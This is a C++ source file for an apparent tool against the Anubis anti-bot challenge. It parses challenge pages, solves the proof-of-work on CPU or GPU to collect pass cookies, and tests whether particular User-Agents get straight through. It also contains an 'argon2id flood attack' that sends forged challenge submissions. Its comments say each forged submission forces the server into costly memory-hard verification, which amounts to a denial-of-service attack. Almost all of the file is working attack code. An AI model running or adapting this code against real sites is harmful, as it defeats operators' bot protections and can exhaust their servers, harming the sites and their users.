#include <string>
#include <exception>
#include <format>
#include <string_view>
#include <chrono>
#include <span>
#include <cstring>
#include <iostream>
#include <optional>
#include <memory>
#include <atomic>

#include <curl/curl.h>

#include <lexbor/css/css.h>
#include <lexbor/html/html.h>
#include <lexbor/dom/dom.h>
#include <lexbor/core/str.h>

#include <htmldocument.h>
#include <work_anubis.h>
#include <solver_anubis.h>

#ifndef THROW_JSON_PARSE_ERR
#define THROW_JSON_PARSE_ERR(result)                                     \
    if (!(result).has_value())                                           \
    {                                                                    \
        std::string msg(simdjson::error_message((result).error()));      \
        throw JSONException(std::format("Json Parsing Error: {}", msg)); \
    }
#endif

namespace anubis
{

    simdjson::error_code tag_invoke(simdjson::deserialize_tag, auto &val, Algorithm &out) noexcept
    {
        static constexpr std::pair<std::string_view, Algorithm> names[] = {
            {"fast", Algorithm::fast},
            {"slow", Algorithm::slow},
            {"sha256", Algorithm::sha256},
            {"argon2id", Algorithm::argon2id},
            {"hashx", Algorithm::hashx},
            {"metarefresh", Algorithm::metarefresh},
            {"preact", Algorithm::preact}};
        std::string_view s;
        SIMDJSON_TRY(val.get_string().get(s));
        for (auto [name, alg] : names)
            if (s == name)
            {
                out = alg;
                return simdjson::SUCCESS;
            }
        return simdjson::INCORRECT_TYPE;
    }
    simdjson::error_code tag_invoke(simdjson::deserialize_tag, auto &val, Rules &out) noexcept
    {
        simdjson::ondemand::object o;
        SIMDJSON_TRY(val.get_object().get(o));
        SIMDJSON_TRY(o["algorithm"].get(out.algorithm));
        // argon2id challenges omit "difficulty" here; treat it as optional (we only need it to solve
        // the fast/slow/sha256 schemes, which always include it).
        {
            simdjson::ondemand::value d;
            auto derr = o["difficulty"].get(d);
            if (derr == simdjson::SUCCESS) { SIMDJSON_TRY(d.get(out.difficulty)); }
            else if (derr == simdjson::NO_SUCH_FIELD) { out.difficulty = 0; }
            else { return derr; }
        }
        return simdjson::SUCCESS;
    }
    simdjson::error_code tag_invoke(simdjson::deserialize_tag, auto &val, Metadata &out) noexcept
    {
        simdjson::ondemand::object o;
        SIMDJSON_TRY(val.get_object().get(o));
        SIMDJSON_TRY(o["Referer"].get(out.Referer)); // use the exact keys from a real payload
        SIMDJSON_TRY(o["User-Agent"].get(out.User_Agent));
        SIMDJSON_TRY(o["X-Real-IP"].get(out.X_Real_IP));
        return simdjson::SUCCESS;
    }
    simdjson::error_code tag_invoke(simdjson::deserialize_tag, auto &val, Challenge &out) noexcept
    {
        simdjson::ondemand::object o;
        SIMDJSON_TRY(val.get_object().get(o));
        SIMDJSON_TRY(o["issuedAt"].get(out.issuedAt));
        SIMDJSON_TRY(o["metadata"].get(out.metadata));
        SIMDJSON_TRY(o["id"].get(out.id));
        SIMDJSON_TRY(o["method"].get(out.method));
        SIMDJSON_TRY(o["randomData"].get(out.randomData));
        SIMDJSON_TRY(o["policyRuleHash"].get(out.policyRuleHash));
        // argon2id challenges omit "difficulty" here too; optional for the same reason as in Rules.
        {
            simdjson::ondemand::value d;
            auto derr = o["difficulty"].get(d);
            if (derr == simdjson::SUCCESS) { SIMDJSON_TRY(d.get(out.difficulty)); }
            else if (derr == simdjson::NO_SUCH_FIELD) { out.difficulty = 0; }
            else { return derr; }
        }
        SIMDJSON_TRY(o["spent"].get(out.spent));
        simdjson::ondemand::value ext;
        SIMDJSON_TRY(o["extensions"].get(ext));
        bool ext_is_null;
        SIMDJSON_TRY(ext.is_null().get(ext_is_null));
        if (ext_is_null)
        {
            out.extensions.clear();
        }
        else
        {
            SIMDJSON_TRY(ext.get(out.extensions));
        }
        return simdjson::SUCCESS;
    }
    simdjson::error_code tag_invoke(simdjson::deserialize_tag, auto &val, ChallengeSpec &out) noexcept
    {
        simdjson::ondemand::object o;
        SIMDJSON_TRY(val.get_object().get(o));
        SIMDJSON_TRY(o["rules"].get(out.rules));
        SIMDJSON_TRY(o["challenge"].get(out.challenge));
        return simdjson::SUCCESS;
    }

    simdjson::ondemand::document AnubisSolver::scriptElementToJsonDocument(lxb_dom_node_t *e)
    {
        if (e == nullptr)
        {
            throw ParseException("Element does not exist");
        }
        if (e->type != LXB_DOM_NODE_TYPE_TEXT)
        {
            throw ParseException("Element is not a <script> element");
        }
        const lexbor_str_t &e_text = reinterpret_cast<lxb_dom_text_t *>(e)->char_data.data;
        parsebuf.resize(e_text.length + simdjson::SIMDJSON_PADDING);
        std::memcpy(parsebuf.data(), e_text.data, e_text.length);
        return parser.iterate(parsebuf.data(), e_text.length, parsebuf.size());
    }

    std::string AnubisSolver::getStringFromTextNode(lxb_dom_node_t *text_node)
    {
        simdjson::ondemand::document text_jsonval = scriptElementToJsonDocument(text_node);
        auto text_maybe = text_jsonval.get_string();
        THROW_JSON_PARSE_ERR(text_maybe);
        return std::string(text_maybe.value());
    }

    void AnubisSolver::parseChallengeSpecFromTextNode(lxb_dom_node_t *text_node)
    {
        simdjson::ondemand::document text_jsonval = scriptElementToJsonDocument(text_node);
        if (auto err = text_jsonval.get(challenge_specification))
            throw JSONException(std::format("JSON parsing error: {}", simdjson::error_message(err)));
    }

    std::vector<std::string> AnubisSolver::extractStyleImportURLs(lxb_dom_node_t *style_node)
    {
        std::vector<std::string> res;

        size_t css_len = 0;
        lxb_char_t *css = lxb_dom_node_text_content(style_node, &css_len);
        if (css == NULL || css_len == 0)
        {
            return res;
        }

        lxb_css_syntax_tokenizer_t *tkz = lxb_css_syntax_tokenizer_create();
        if (lxb_css_syntax_tokenizer_init(tkz) != LXB_STATUS_OK)
        {
            lxb_dom_document_destroy_text(style_node->owner_document, css);
            lxb_css_syntax_tokenizer_destroy(tkz);
            return res;
        }

        lxb_css_syntax_tokenizer_buffer_set(tkz, css, css_len);

        const lxb_css_syntax_token_t *token = lxb_css_syntax_token(tkz);
        while (token != NULL && token->type != LXB_CSS_SYNTAX_TOKEN__EOF)
        {
            if (token->type == LXB_CSS_SYNTAX_TOKEN_AT_KEYWORD)
            {
                const lxb_css_syntax_token_at_keyword_t *at = lxb_css_syntax_token_at_keyword(token);

                if (at->length == 6 && lexbor_str_data_ncasecmp(at->data, (const lxb_char_t *)"import", 6))
                {
                    lxb_css_syntax_token_consume(tkz);
                    token = lxb_css_syntax_token(tkz);

                    /* Skip whitespace and comments */
                    while (token != NULL && (token->type == LXB_CSS_SYNTAX_TOKEN_WHITESPACE ||
                                             token->type == LXB_CSS_SYNTAX_TOKEN_COMMENT))
                    {
                        lxb_css_syntax_token_consume(tkz);
                        token = lxb_css_syntax_token(tkz);
                    }

                    if (token == NULL)
                        break;

                    /* Case 1: @import "style.css"; or @import url(style.css); */
                    if (token->type == LXB_CSS_SYNTAX_TOKEN_STRING ||
                        token->type == LXB_CSS_SYNTAX_TOKEN_URL)
                    {
                        const lxb_css_syntax_token_string_t *str = lxb_css_syntax_token_string(token);
                        res.emplace_back(reinterpret_cast<const char *>(str->data), str->length);
                    }
                    /* Case 2: @import url("style.css"); */
                    else if (token->type == LXB_CSS_SYNTAX_TOKEN_FUNCTION)
                    {
                        const lxb_css_syntax_token_function_t *fn = lxb_css_syntax_token_function(token);
                        if (fn->length == 3 && lexbor_str_data_ncasecmp(fn->data, (const lxb_char_t *)"url", 3))
                        {
                            lxb_css_syntax_token_consume(tkz);
                            token = lxb_css_syntax_token(tkz);

                            while (token != NULL && (token->type == LXB_CSS_SYNTAX_TOKEN_WHITESPACE ||
                                                     token->type == LXB_CSS_SYNTAX_TOKEN_COMMENT))
                            {
                                lxb_css_syntax_token_consume(tkz);
                                token = lxb_css_syntax_token(tkz);
                            }

                            if (token != NULL && token->type == LXB_CSS_SYNTAX_TOKEN_STRING)
                            {
                                const lxb_css_syntax_token_string_t *str = lxb_css_syntax_token_string(token);
                                res.emplace_back(reinterpret_cast<const char *>(str->data), str->length);
                            }
                        }
                    }
                }
            }

            lxb_css_syntax_token_consume(tkz);
            token = lxb_css_syntax_token(tkz);
        }

        lxb_css_syntax_tokenizer_destroy(tkz);
        lxb_dom_document_destroy_text(style_node->owner_document, css);
        return res;
    }

    std::string AnubisSolver::chooseRedirect(std::string_view current_url, std::string_view public_url)
    {
        if (!public_url.empty() && current_url.starts_with(public_url))
        {
            auto redir_pos = current_url.find("redir=");
            if (redir_pos == std::string::npos)
            {
                throw ParseException("Redirect URL not found in current URL");
            }
            size_t i;
            for (i = redir_pos + 6; i < current_url.size(); i++)
            {
                if (current_url[i] == '&')
                    break;
            }
            return std::string(&current_url[redir_pos + 6], &current_url[i]);
        }
        else
        {
            return std::string(current_url);
        }
    }

    namespace
    {
        // RAII wrapper for libcurl's URL API, which does RFC 3986 resolution and query encoding
        struct CurlUrl
        {
            CURLU *h = curl_url();
            ~CurlUrl() { curl_url_cleanup(h); }
            CurlUrl() = default;
            CurlUrl(const CurlUrl &) = delete;
            CurlUrl &operator=(const CurlUrl &) = delete;

            bool set(CURLUPart part, const std::string &value, unsigned int flags = 0)
            {
                return curl_url_set(h, part, value.c_str(), flags) == CURLUE_OK;
            }
            std::string str() const
            {
                char *out = nullptr;
                if (curl_url_get(h, CURLUPART_URL, &out, 0) != CURLUE_OK)
                    return {};
                std::string s(out);
                curl_free(out);
                return s;
            }
        };
    }

    // Resolve `ref` (absolute, "//host/..", "/path" or "path") against `base`, like a browser would
    std::string AnubisSolver::resolveURL(std::string_view base, std::string_view ref)
    {
        CurlUrl u;
        if (!u.set(CURLUPART_URL, std::string(base)) || !u.set(CURLUPART_URL, std::string(ref)))
            throw ParseException(std::format("Cannot resolve URL '{}' against '{}'", ref, base));
        return u.str();
    }

    std::string AnubisSolver::makePassURL(std::string_view base_prefix, std::string_view id, std::string_view hash_hex_string, std::string_view nonce_decimal_string, std::string_view redirect_URL, std::string_view elapsed_ms_decimal_string)
    {
        // base_prefix is a path ("" by default), so the endpoint is relative to the protected site's origin
        CurlUrl u;
        if (!u.set(CURLUPART_URL, protected_url) ||
            !u.set(CURLUPART_URL, std::format("{}/.within.website/x/cmd/anubis/api/pass-challenge", base_prefix)))
            throw ParseException("Cannot build pass-challenge URL");
        // Each value is percent-encoded, so a redirect URL containing '?' or '&' stays one parameter
        const std::pair<const char *, std::string_view> params[] = {
            {"id", id},
            {"response", hash_hex_string},
            {"nonce", nonce_decimal_string},
            {"redir", redirect_URL},
            {"elapsedTime", elapsed_ms_decimal_string}};
        for (auto [key, value] : params)
            if (!u.set(CURLUPART_QUERY, std::format("{}={}", key, value), CURLU_APPENDQUERY | CURLU_URLENCODE))
                throw ParseException("Cannot build pass-challenge URL");
        return u.str();
    }

    std::string AnubisSolver::hashToHexString(const std::array<uint8_t, 32> &hash)
    {
        static constexpr char digits[] = "0123456789abcdef";
        std::string res(hash.size() * 2, '\0');
        for (size_t i = 0; i < hash.size(); i++)
        {
            res[i * 2] = digits[hash[i] >> 4];
            res[i * 2 + 1] = digits[hash[i] & 0x0f];
        }
        return res;
    }

    std::vector<uint8_t> AnubisSolver::hexToBytes(std::string_view hex)
    {
        auto nibble = [&](char c) -> uint8_t
        {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            throw ParseException("randomData is not a hex string");
        };
        if (hex.size() % 2 != 0)
            throw ParseException("randomData has an odd number of hex digits");
        std::vector<uint8_t> out(hex.size() / 2);
        for (size_t i = 0; i < out.size(); i++)
            out[i] = static_cast<uint8_t>(nibble(hex[2 * i]) << 4 | nibble(hex[2 * i + 1]));
        return out;
    }

    AnubisSolver::AnubisSolver(std::string protected_url) : protected_url(std::move(protected_url)),
                                                            parser(),
                                                            parsebuf()
    {
        session = std::make_shared<cpr::Session>();
        session->SetHeader(cpr::Header{
            {"User-Agent", kBrowserUserAgent},
            {"Accept", "text/html,*/*"},
            {"Accept-Encoding", "gzip"}});
        // Lets curl decode the gzip bodies the header above asks for (on every request, not just the first)
        session->SetAcceptEncoding(cpr::AcceptEncoding{});
    }

    // --- parsing / solve-input extraction (runs after the challenge GET completes) -------------
    void AnubisSolver::ingestChallenge(cpr::Response &response)
    {
        if (response.error)
            throw HTTPException(std::format("GET {} failed: {}", protected_url, response.error.message));
        if (response.status_code >= 400)
            std::cerr << "Warning: challenge page returned HTTP " << response.status_code << std::endl;
        // The verification cookie set by this response now lives in the session's cookie jar

        auto htmldoc = HTMLDocument(response);
        // Anubis puts these <script type="application/json"> elements in <head>, so search the whole document.
        auto scriptText = [&](const char *id) -> lxb_dom_node_t *
        {
            lxb_dom_node_t *el = htmldoc.getElementById(id, htmldoc.root());
            if (el == nullptr || el->first_child == nullptr)
                throw ParseException("URL does not point to a page protected by an Anubis challenge");
            return el->first_child;
        };
        lxb_dom_node_t *prefix_text_node = scriptText("anubis_base_prefix");
        lxb_dom_node_t *public_url_text_node = scriptText("anubis_public_url");
        lxb_dom_node_t *blob_text_node = scriptText("anubis_challenge");
        if (prefix_text_node->type != LXB_DOM_NODE_TYPE_TEXT || public_url_text_node->type != LXB_DOM_NODE_TYPE_TEXT || blob_text_node->type != LXB_DOM_NODE_TYPE_TEXT)
        {
            throw ParseException("Anubis settings found but not in expected <script> element");
        }

        base_prefix = getStringFromTextNode(prefix_text_node);
        public_url = getStringFromTextNode(public_url_text_node);
        parseChallengeSpecFromTextNode(blob_text_node);

        for (auto &extension : challenge_specification.challenge.extensions)
        {
            if (extension == "css-load")
            {
                // Replaying the @import subresources only matters when imitating a browser; the
                // batch engine skips them so handleResponse never blocks the network driver.
                if (!replay_subresources)
                    continue;
                lxb_dom_collection_t *style_elems = htmldoc.getElementsByTag("style", htmldoc.head());
                size_t count = lxb_dom_collection_length(style_elems);
                std::vector<std::string> urls;
                for (size_t i = 0; i < count; i++)
                {
                    std::vector<std::string> found = extractStyleImportURLs(lxb_dom_collection_node(style_elems, i));
                    urls.insert(urls.end(), found.begin(), found.end());
                }
                lxb_dom_collection_destroy(style_elems, true);
                for (std::string &url : urls)
                {
                    session->SetUrl(cpr::Url{resolveURL(protected_url, url)});
                    (void)session->Get();
                }
            }
            else
            {
                throw ParseException(std::format("Unknown extension: {}", extension));
            }
        }

        // Work out what to solve, so solve() is pure compute with no parsing.
        switch (challenge_specification.rules.algorithm)
        {
        case Algorithm::fast:
        case Algorithm::slow:
            is_wasm = false;
            seed_bytes.assign(challenge_specification.challenge.randomData.begin(),
                              challenge_specification.challenge.randomData.end());
            difficulty_bits = 4 * challenge_specification.rules.difficulty;
            break;
        case Algorithm::sha256:
            is_wasm = true;
            seed_bytes = hexToBytes(challenge_specification.challenge.randomData);
            difficulty_bits = challenge_specification.rules.difficulty;
            break;
        default:
            throw std::runtime_error("Unsupported Algorithm");
        }
    }

    void AnubisSolver::ingestSubmit(cpr::Response &response)
    {
        if (response.error)
            throw HTTPException(std::format("pass-challenge request failed: {}", response.error.message));
        if (response.status_code >= 400)
            throw HTTPException(std::format("pass-challenge rejected the solution (HTTP {})", response.status_code));
        pass_cookies = response.cookies;
        success = true;
    }

    // --- batch::Job interface ------------------------------------------------------------------
    batch::Stage AnubisSolver::stage() const
    {
        if (step == 1)
            return batch::Stage::Solve;
        if (step >= 3)
            return batch::Stage::Done;
        return batch::Stage::Request;
    }

    cpr::MultiPerform::HttpMethod AnubisSolver::prepareRequest()
    {
        if (step == 0)
        {
            session->SetUrl(cpr::Url{protected_url});
            return cpr::MultiPerform::HttpMethod::GET_REQUEST;
        }
        // step == 2: build the pass-challenge URL from the solved nonce
        std::string hashHex = hashToHexString(solve_result.hash);
        std::string nonceDec = std::to_string(solve_result.nonce);
        std::string solveTimeStr = std::to_string(solve_ms);
        std::string pass_url = makePassURL(base_prefix, challenge_specification.challenge.id,
                                           hashHex, nonceDec, chooseRedirect(protected_url, public_url), solveTimeStr);
        session->SetUrl(cpr::Url{pass_url});
        return cpr::MultiPerform::HttpMethod::GET_REQUEST;
    }

    void AnubisSolver::handleResponse(cpr::Response &resp)
    {
        if (step == 0)
        {
            ingestChallenge(resp);
            step = 1;
        }
        else // step == 2
        {
            ingestSubmit(resp);
            step = 3;
        }
    }

    void AnubisSolver::solve(bool gpu)
    {
        auto seed_span = std::span<uint8_t>(seed_bytes);
        const auto t0 = std::chrono::high_resolution_clock::now();
        std::optional<AnubisResult> result;
        if (!is_wasm)
        {
            result = gpu ? do_anubis_js_gpu(seed_span, difficulty_bits)
                         : do_anubis_js_singlethreaded_cpu(seed_span, difficulty_bits);
        }
        else
        {
            result = gpu ? do_anubis_wasm_gpu(seed_span, difficulty_bits)
                         : do_anubis_wasm_singlethreaded_cpu(seed_span, difficulty_bits);
        }
        const auto t1 = std::chrono::high_resolution_clock::now();
        solve_ms = std::chrono::duration_cast<std::chrono::milliseconds>(t1 - t0).count();
        if (!result.has_value())
            throw std::runtime_error("Unable to find a nonce that satisfies the difficulty requirements");
        solve_result = result.value();
        solve_hashes = solve_result.nonce; // ~hashes examined (exact for CPU, proxy for GPU)
        step = 2;
    }

    cpr::Cookies AnubisSolver::accessProtectedResource(bool gpu)
    {
        // Run the same phases synchronously, replaying subresources for browser fidelity.
        replay_subresources = true;

        (void)prepareRequest();
        cpr::Response challenge = session->Get();
        handleResponse(challenge);

        solve(gpu);

        (void)prepareRequest();
        cpr::Response pass = session->Get();
        handleResponse(pass);

        return pass_cookies;
    }

    std::unique_ptr<batch::Job> makeJob(const std::string &protected_url)
    {
        return std::make_unique<AnubisSolver>(protected_url);
    }

    namespace
    {
        // True if the body looks like an Anubis challenge interstitial rather than the protected
        // content. We key off the markers the solver itself parses (the challenge <script> blocks)
        // and the Anubis API path, which are stable across the JS/WASM challenge methods. We do NOT
        // assume the bypass happened: every response is inspected.
        bool looksLikeAnubisChallenge(const std::string &body)
        {
            return body.find("anubis_challenge") != std::string::npos ||
                   body.find("anubis_base_prefix") != std::string::npos ||
                   body.find("within.website/x/cmd/anubis") != std::string::npos;
        }

        // A batch::Job that GETs the protected URL once with a chosen User-Agent and classifies the
        // response as let-through / challenged / error. No proof-of-work is ever solved.
        class UaBypassJob : public batch::Job
        {
            std::string url;
            std::shared_ptr<std::atomic<uint64_t>> challenged;
            int step = 0; // 0 = GET, 1 = done

        public:
            UaBypassJob(std::string url, const std::string &user_agent,
                        std::shared_ptr<std::atomic<uint64_t>> challenged)
                : url(std::move(url)), challenged(std::move(challenged))
            {
                session = std::make_shared<cpr::Session>();
                // Deliberately omit the browser User-Agent. An empty string makes libcurl send no
                // User-Agent header at all; a supplied value is sent verbatim.
                session->SetHeader(cpr::Header{
                    {"Accept", "text/html,*/*"},
                    {"Accept-Encoding", "gzip"}});
                session->SetUserAgent(cpr::UserAgent{user_agent});
                session->SetAcceptEncoding(cpr::AcceptEncoding{});
            }

            batch::Stage stage() const override { return step == 0 ? batch::Stage::Request : batch::Stage::Done; }

            cpr::MultiPerform::HttpMethod prepareRequest() override
            {
                session->SetUrl(cpr::Url{url});
                return cpr::MultiPerform::HttpMethod::GET_REQUEST;
            }

            void handleResponse(cpr::Response &resp) override
            {
                step = 1; // one shot, always done after the GET
                if (resp.error)
                {
                    error = std::format("GET {} failed: {}", url, resp.error.message);
                    success = false;
                    return;
                }
                if (resp.status_code >= 400)
                {
                    error = std::format("HTTP {}", resp.status_code);
                    success = false;
                    return;
                }
                if (looksLikeAnubisChallenge(resp.text))
                {
                    challenged->fetch_add(1, std::memory_order_relaxed);
                    error = "challenged (Anubis served a challenge)";
                    success = false;
                    return;
                }
                // No challenge markers and a non-error status: the request was let straight through.
                success = true;
            }

            void solve(bool) override {} // never reached: no Solve stage

            // These requests go straight at the protected resource (no challenge involved).
            batch::Traffic trafficClass() const override { return batch::Traffic::Protected; }
        };
    }

    std::unique_ptr<batch::Job> makeUaBypassJob(const std::string &protected_url,
                                                const std::string &user_agent,
                                                std::shared_ptr<std::atomic<uint64_t>> challenged)
    {
        return std::make_unique<UaBypassJob>(protected_url, user_agent, std::move(challenged));
    }

    // --- argon2id flood attack -----------------------------------------------------------------

    const char *algorithmName(Algorithm algorithm)
    {
        switch (algorithm)
        {
        case Algorithm::fast: return "fast";
        case Algorithm::slow: return "slow";
        case Algorithm::sha256: return "sha256";
        case Algorithm::argon2id: return "argon2id";
        case Algorithm::hashx: return "hashx";
        case Algorithm::metarefresh: return "metarefresh";
        case Algorithm::preact: return "preact";
        case Algorithm::unset:
        default: return "none";
        }
    }

    Algorithm AnubisSolver::probeChallenge()
    {
        session->SetUrl(cpr::Url{protected_url});
        cpr::Response response = session->Get();
        if (response.error)
            throw HTTPException(std::format("GET {} failed: {}", protected_url, response.error.message));
        probe_cookies = response.cookies;

        auto htmldoc = HTMLDocument(response);
        // Absence of the challenge <script> means we were let straight through (redirected to the
        // real page), not challenged. Don't throw: the caller decides what to do about that.
        if (htmldoc.getElementById("anubis_challenge", htmldoc.root()) == nullptr)
            return Algorithm::unset;

        auto scriptText = [&](const char *id) -> lxb_dom_node_t *
        {
            lxb_dom_node_t *el = htmldoc.getElementById(id, htmldoc.root());
            if (el == nullptr || el->first_child == nullptr)
                throw ParseException("Anubis challenge page is missing expected <script> elements");
            return el->first_child;
        };
        base_prefix = getStringFromTextNode(scriptText("anubis_base_prefix"));
        public_url = getStringFromTextNode(scriptText("anubis_public_url"));
        parseChallengeSpecFromTextNode(scriptText("anubis_challenge"));
        // Precompute the redirect target. For a forged submission the redirect is cosmetic (we never
        // pass), so fall back to the protected URL if it cannot be derived rather than failing.
        try {
            redir_cached = chooseRedirect(protected_url, public_url);
        } catch (const std::exception&) {
            redir_cached = protected_url;
        }
        return challenge_specification.rules.algorithm;
    }

    cpr::Cookies AnubisSolver::challengeCookies() const
    {
        return probe_cookies;
    }

    std::string AnubisSolver::buildFakePassURL(uint64_t nonce)
    {
        // A wrong, correctly-shaped response hash (64 hex chars, like the WASM/sha256 digest). The
        // server still has to recompute the hash for this nonce to reject it — which for argon2id is
        // the expensive, memory-hard operation this attack forces it to do per forged submission.
        static const std::string fake_response(64, '0');
        return makePassURL(base_prefix, challenge_specification.challenge.id, fake_response,
                           std::to_string(nonce), redir_cached, "1000");
    }

    namespace
    {
        // GETs one (forged) pass-challenge URL, carrying the verification cookie so the server treats
        // it as a genuine submission and does the verification work. The response is never inspected:
        // every forged nonce that reaches the server counts as sent.
        class ArgonFloodJob : public batch::Job
        {
            std::string url;
            int step = 0;

        public:
            ArgonFloodJob(std::string url, const cpr::Cookies &cookies) : url(std::move(url))
            {
                session = std::make_shared<cpr::Session>();
                session->SetHeader(cpr::Header{
                    {"User-Agent", kBrowserUserAgent},
                    {"Accept", "text/html,*/*"},
                    {"Accept-Encoding", "gzip"}});
                session->SetAcceptEncoding(cpr::AcceptEncoding{});
                session->SetCookies(cookies);
            }

            batch::Stage stage() const override { return step == 0 ? batch::Stage::Request : batch::Stage::Done; }

            cpr::MultiPerform::HttpMethod prepareRequest() override
            {
                session->SetUrl(cpr::Url{url});
                return cpr::MultiPerform::HttpMethod::GET_REQUEST;
            }

            void handleResponse(cpr::Response &resp) override
            {
                step = 1;
                if (resp.error)
                {
                    error = std::format("pass-challenge request failed: {}", resp.error.message);
                    success = false;
                    return;
                }
                success = true; // any response = the forged solution was delivered and processed
            }

            void solve(bool) override {} // never reached: no Solve stage
        };
    }

    std::unique_ptr<batch::Job> makeArgonFloodJob(const std::string &pass_url, const cpr::Cookies &cookies)
    {
        return std::make_unique<ArgonFloodJob>(pass_url, cookies);
    }
}
